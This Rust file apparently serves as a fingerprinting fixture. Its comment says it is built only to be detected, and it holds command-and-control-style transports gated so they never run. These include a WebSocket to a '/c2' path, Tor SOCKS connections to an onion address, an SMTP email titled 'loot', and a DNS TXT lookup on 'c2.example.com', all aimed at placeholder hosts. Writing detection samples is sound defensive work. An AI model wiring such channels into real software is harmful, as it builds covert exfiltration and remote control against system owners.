// C2-style transports: WebSocket, SOCKS, SMTP, DNS, raw rustls. Built only to be fingerprinted.
use std::io::{Read, Write};
use std::sync::Arc;
#[tokio::main]
async fn main() {
    let live = std::env::args().count() > 99;
    if live {
        if let Ok((mut ws, _)) = tungstenite::connect("ws://127.0.0.1:9001/c2") {
            let _ = ws.send(tungstenite::Message::Text("hello".into()));
            if let Ok(m) = ws.read() { println!("{}", m.len()); }
        }
        if let Ok((ws, _)) = tokio_tungstenite::connect_async("ws://127.0.0.1:9001/a").await {
            use futures_util::{SinkExt, StreamExt};
            let (mut w, mut r) = ws.split();
            let _ = w.send(tokio_tungstenite::tungstenite::Message::Binary(vec![1, 2, 3].into())).await;
            let _ = r.next().await;
        }
        if let Ok(mut s) = socks::Socks5Stream::connect("127.0.0.1:9050", "example.onion:80") {
            let _ = s.write_all(b"GET / HTTP/1.0\r\n\r\n");
            let mut v = Vec::new();
            let _ = s.read_to_end(&mut v);
        }
        if let Ok(mut s) = tokio_socks::tcp::Socks5Stream::connect("127.0.0.1:9050", "example.com:443").await {
            use tokio::io::AsyncWriteExt;
            let _ = s.write_all(b"x").await;
        }
        use lettre::Transport;
        let email = lettre::Message::builder()
            .from("a@example.com".parse().unwrap())
            .to("b@example.com".parse().unwrap())
            .subject("loot")
            .body(String::from("data"))
            .unwrap();
        if let Ok(t) = lettre::SmtpTransport::relay("smtp.example.com") {
            let m = t.credentials(lettre::transport::smtp::authentication::Credentials::new("u".into(), "p".into())).build();
            let _ = m.send(&email);
        }
        use hickory_resolver::config::{ResolverConfig, ResolverOpts};
        if let Ok(r) = hickory_resolver::Resolver::new(ResolverConfig::default(), ResolverOpts::default()) {
            if let Ok(a) = r.lookup_ip("example.com") { for ip in a.iter() { println!("{}", ip); } }
            let _ = r.txt_lookup("c2.example.com");
        }
        let mut roots = rustls::RootCertStore::empty();
        roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
        let cfg = rustls::ClientConfig::builder_with_provider(Arc::new(rustls::crypto::ring::default_provider()))
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_root_certificates(roots)
            .with_no_client_auth();
        let name = rustls::pki_types::ServerName::try_from("example.com").unwrap();
        if let Ok(mut c) = rustls::ClientConnection::new(Arc::new(cfg), name) {
            if let Ok(mut tcp) = std::net::TcpStream::connect("93.184.216.34:443") {
                let mut tls = rustls::Stream::new(&mut c, &mut tcp);
                let _ = tls.write_all(b"GET / HTTP/1.1\r\nHost: example.com\r\n\r\n");
            }
        }
    }
    println!("{}", live);
}
